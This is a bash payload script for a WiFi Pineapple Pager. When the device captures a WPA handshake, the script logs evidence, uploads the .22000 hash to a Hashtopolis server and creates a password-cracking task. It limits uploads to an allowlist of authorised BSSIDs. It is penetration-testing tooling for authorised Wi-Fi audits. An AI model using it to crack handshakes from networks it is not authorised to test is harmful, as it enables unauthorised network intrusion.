#!/bin/bash
# CastleStrike WiFi Pineapple Pager: automatic WPA handshake upload
# Hashtopolis API v2 (target: 1.2.1); adapted from Hunt-z / ironwill647.
# Pager handshake_captured handler. Uses the Pager-provided .22000 file, not PCAP.
set -u
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
CONFIG_FILE="$SCRIPT_DIR/config.sh"
# Pager alert runtime may stage/copy payload.sh without adjacent config.sh.
# Fall back only to this fixed private installation location, not the CWD.
PERSISTENT_CONFIG="/root/payloads/alerts/handshake_captured/castlestrike_hashtopolis/config.sh"
if [ ! -f "$CONFIG_FILE" ] && [ -f "$PERSISTENT_CONFIG" ]; then
  CONFIG_FILE="$PERSISTENT_CONFIG"
fi

# Keep diagnostics even when the Pager alert UI discards stdout/stderr.
LOG_DIR="/root/loot/castlestrike"
LOG_FILE="$LOG_DIR/hashtopolis-upload.log"
umask 077
mkdir -p "$LOG_DIR" 2>/dev/null || true
log_event() {
  local message="$*"
  # Never include credentials, raw hashes or capture contents in logs.
  if [ -d "$LOG_DIR" ]; then
    printf '%s %s\n' "$(date '+%Y-%m-%dT%H:%M:%S%z')" "$message" >> "$LOG_FILE" 2>/dev/null || true
  fi
}
notify_error() {
  log_event "ERROR: $*"
  if command -v ERROR_DIALOG >/dev/null 2>&1; then ERROR_DIALOG "Hashtopolis: $*"; else printf 'Hashtopolis error: %s\n' "$*" >&2; fi
}
notify_success() {
  log_event "SUCCESS: $*"
  if command -v ALERT >/dev/null 2>&1; then ALERT "Hashtopolis: $*"; else printf 'Hashtopolis: %s\n' "$*"; fi
}
fail() { notify_error "$*"; exit 1; }
log_event "INVOKED: handshake_captured payload started (script_dir=$SCRIPT_DIR)"
log_event "CONFIG: using ${CONFIG_FILE}"
# Stage 1: Record every Pager handshake event, regardless of upload scope.
# Original capture files remain under /root/loot/handshakes (no moves/deletions).
# SHA-256 and path are recorded; no secrets, credential material, or packet data
# are copied into the manifest. Never auto-submit arbitrary BSSIDs to Hashtopolis.
EVIDENCE_MANIFEST="$LOG_DIR/handshake-evidence.tsv"
# On Pager firmware /root may resolve to /mmc/root. Compare canonical paths.
HANDSHAKE_ROOT="$(readlink -f /root/loot/handshakes 2>/dev/null)"
[ -n "$HANDSHAKE_ROOT" ] || HANDSHAKE_ROOT="/root/loot/handshakes"
record_evidence() {
  local kind="$1" original="$2" resolved digest
  [ -n "$original" ] || return 0
  resolved="$(readlink -f "$original" 2>/dev/null)" || resolved=""
  case "$resolved" in
    "$HANDSHAKE_ROOT"/*) ;;
    *) log_event "EVIDENCE: $kind event path not within handshake loot directory; skipped"; return 0 ;;
  esac
  [ -f "$resolved" ] && [ -s "$resolved" ] || {
    log_event "EVIDENCE: $kind file missing/empty"
    return 0
  }
  if ! command -v sha256sum >/dev/null 2>&1; then
    log_event "EVIDENCE: sha256sum unavailable; $kind not recorded"
    return 0
  fi
  digest="$(sha256sum "$resolved" 2>/dev/null)" || {
    log_event "EVIDENCE: $kind checksum failed"
    return 0
  }
  digest="${digest%% *}"
  # Keep a simple tab-separated manifest; file paths under the Pager's loot
  # directory are firmware-produced. Strip record delimiters defensively.
  resolved="$(printf '%s' "$resolved" | tr '\t\r\n' '___')"
  printf '%s\t%s\t%s\t%s\n' "$(date '+%Y-%m-%dT%H:%M:%S%z')" "$kind" "$digest" "$resolved" >> "$EVIDENCE_MANIFEST"
  log_event "EVIDENCE: $kind SHA-256 $digest recorded"
}
record_evidence "pcap" "${_ALERT_HANDSHAKE_PCAP_PATH:-}"
record_evidence "22000" "${_ALERT_HANDSHAKE_HASHCAT_PATH:-}"

[ -f "$CONFIG_FILE" ] || fail "Missing config.sh"
# shellcheck source=config.sh
source "$CONFIG_FILE"
command -v curl >/dev/null 2>&1 || fail "curl is required"
command -v jq >/dev/null 2>&1 || fail "jq is required"
command -v base64 >/dev/null 2>&1 || fail "base64 is required"
case "${HASHTOPOLIS_API_URL:-}" in
  http://*|https://*) ;;
  *) fail "Set HASHTOPOLIS_API_URL in config.sh" ;;
esac
HASHTOPOLIS_API_URL="${HASHTOPOLIS_API_URL%/}"
[ "${HASHTOPOLIS_TOKEN:-}" != "REPLACE_WITH_SCOPED_API_TOKEN" ] && [ -n "${HASHTOPOLIS_TOKEN:-}" ] || fail "Set scoped Hashtopolis API token"
if [ "${REQUIRE_HTTPS:-true}" = true ]; then
  case "$HASHTOPOLIS_API_URL" in https://*) ;; *) fail "HTTPS required; use a VPN/TLS endpoint" ;; esac
fi

# Stage 2: Automatic hashlist submission and password-auditing tasks remain\n# restricted to explicitly authorized BSSIDs. Evidence logging above never\n# depends on this allowlist.
AP_MAC="${_ALERT_HANDSHAKE_AP_MAC_ADDRESS:-}"
AP_MAC="$(printf '%s' "$AP_MAC" | tr '[:upper:]' '[:lower:]')"
[ -n "$AP_MAC" ] || fail "No AP MAC supplied: event documented; no Hashtopolis submission"
[ -n "${AUTHORIZED_BSSIDS:-}" ] || fail "No authorized upload BSSIDs configured: evidence retained locally"
allowed=false
IFS=',' read -ra ADDRESSES <<< "$AUTHORIZED_BSSIDS"
for candidate in "${ADDRESSES[@]}"; do
  candidate="$(printf '%s' "$candidate" | tr -d '[:space:]' | tr '[:upper:]' '[:lower:]')"
  if [ "$candidate" = "$AP_MAC" ]; then allowed=true; break; fi
done
[ "$allowed" = true ] || fail "Evidence retained locally; Hashtopolis submission skipped (BSSID not authorized)"

HASHFILE="${_ALERT_HANDSHAKE_HASHCAT_PATH:-}"
[ -f "$HASHFILE" ] && [ -s "$HASHFILE" ] || fail "Handshake .22000 file missing or empty"
case "${HASH_TYPE:-22000}" in 22000) ;; *) fail "Only WPA 22000 supported" ;; esac
for var in PRETASK_ID CRACKER_BINARY_ID ACCESS_GROUP_ID; do
  value="${!var:-}"
  [[ "$value" =~ ^[0-9]+$ ]] || fail "$var must be a numeric ID"
done

# Restrict local process access: bearer authorization headers can be visible in
# process listings on some platforms. Body and responses are private temp files.
tmpdir="$(mktemp -d)" || fail "Cannot create temp directory"
chmod 700 "$tmpdir"
trap 'rm -rf "$tmpdir"' EXIT
request() {
  method="$1"; endpoint="$2"; input="${3:-}"
  if [ -n "$input" ]; then
    status="$(curl -sS --connect-timeout 8 --max-time 60 -X "$method" \
      -H "Authorization: Bearer $HASHTOPOLIS_TOKEN" -H "Content-Type: application/json" \
      --data-binary "@$input" -o "$tmpdir/response" -w '%{http_code}' \
      "$HASHTOPOLIS_API_URL$endpoint")" || return 1
  else
    status="$(curl -sS --connect-timeout 8 --max-time 60 -X "$method" \
      -H "Authorization: Bearer $HASHTOPOLIS_TOKEN" \
      -o "$tmpdir/response" -w '%{http_code}' "$HASHTOPOLIS_API_URL$endpoint")" || return 1
  fi
  log_event "API: $method $endpoint HTTP $status"
  if ! [[ "$status" =~ ^2[0-9][0-9]$ ]]; then
    local problem
    problem="$(jq -r '.title // .errors[0].title // .message // "request rejected"' "$tmpdir/response" 2>/dev/null | head -c 200)"
    log_event "API failure: $problem"
    return 1
  fi
  jq -e . "$tmpdir/response" >/dev/null 2>&1
}

# PCAP is used only for display metadata. The original .22000 is transmitted.
SSID="UNKNOWN_SSID"
PCAP="${_ALERT_HANDSHAKE_PCAP_PATH:-}"
if [ -f "$PCAP" ] && command -v tcpdump >/dev/null 2>&1; then
  extracted="$(tcpdump -r "$PCAP" -e -s 256 2>/dev/null | sed -n 's/.*Beacon (\([^)]*\)).*/\1/p' | head -n 1)"
  [ -z "$extracted" ] || SSID="$extracted"
fi
SSID="$(printf '%s' "$SSID" | tr -cd '[:alnum:]_-')"
[ -n "$SSID" ] || SSID="UNKNOWN_SSID"
NAME="WPA_${SSID}_${AP_MAC}_$(date +%s)"
BASE64="$(base64 -w 0 "$HASHFILE")" || fail "Cannot encode hash file"
jq -n --arg name "$NAME" --arg file "$BASE64" \
  --argjson group "$ACCESS_GROUP_ID" --argjson hashType 22000 \
  --argjson secret "${SECRET_HASHLIST:-true}" \
  '{data:{type:"Hashlist",attributes:{name:$name,hashTypeId:$hashType,format:0,separator:":",isSalted:false,isHexSalt:false,accessGroupId:$group,useBrain:false,brainFeatures:0,sourceType:"paste",sourceData:$file,isSecret:$secret,isArchived:false}}}' > "$tmpdir/hashlist.json"
unset BASE64
request POST "/ui/hashlists" "$tmpdir/hashlist.json" || fail "Hashlist upload rejected"
HASHLIST_ID="$(jq -r '.data.id // empty' "$tmpdir/response")"
[[ "$HASHLIST_ID" =~ ^[0-9]+$ ]] || fail "Hashlist uploaded but ID was missing"

# Read the preconfigured task; copy its supported fields to the API v2 task model.
request GET "/ui/pretasks/$PRETASK_ID" || fail "Hashlist $HASHLIST_ID saved; cannot read pretask"
cp "$tmpdir/response" "$tmpdir/pretask.json"
request GET "/ui/pretasks/$PRETASK_ID/pretaskFiles" || fail "Hashlist $HASHLIST_ID saved; cannot read pretask files"
cp "$tmpdir/response" "$tmpdir/pretask_files.json"
jq -n --slurpfile p "$tmpdir/pretask.json" --slurpfile f "$tmpdir/pretask_files.json" \
  --arg name "$NAME" --argjson hashlist "$HASHLIST_ID" \
  --argjson binary "$CRACKER_BINARY_ID" '
  ($p[0].data.attributes) as $t |
  {data:{type:"Task",attributes:{
    taskName:$name,hashlistId:$hashlist,crackerBinaryId:$binary,
    attackCmd:$t.attackCmd,chunkTime:$t.chunkTime,statusTimer:$t.statusTimer,
    useNewBench:($t.useNewBench // true),
    isCpuTask:($t.isCpuTask // false),isSmall:($t.isSmall // false),
    priority:($t.priority // 100),maxAgents:($t.maxAgents // 0),
    files:([$f[0].data[]?.id | tonumber]),notes:"Auto-created by CastleStrike Pager",
    preprocessorId:0,usePreprocessor:false,preprocessorCommand:"",
    skipKeyspace:0,staticChunks:0,chunkSize:0,forcePipe:false,isArchived:false
  }}}' > "$tmpdir/task.json" || fail "Failed to prepare task from pretask"
request POST "/ui/tasks" "$tmpdir/task.json" || fail "Hashlist $HASHLIST_ID uploaded, but task creation failed (check pretask files/config)"
TASK_ID="$(jq -r '.data.id // empty' "$tmpdir/response")"
notify_success "Uploaded lab hashlist $HASHLIST_ID; created task ${TASK_ID:-unknown}"
exit 0
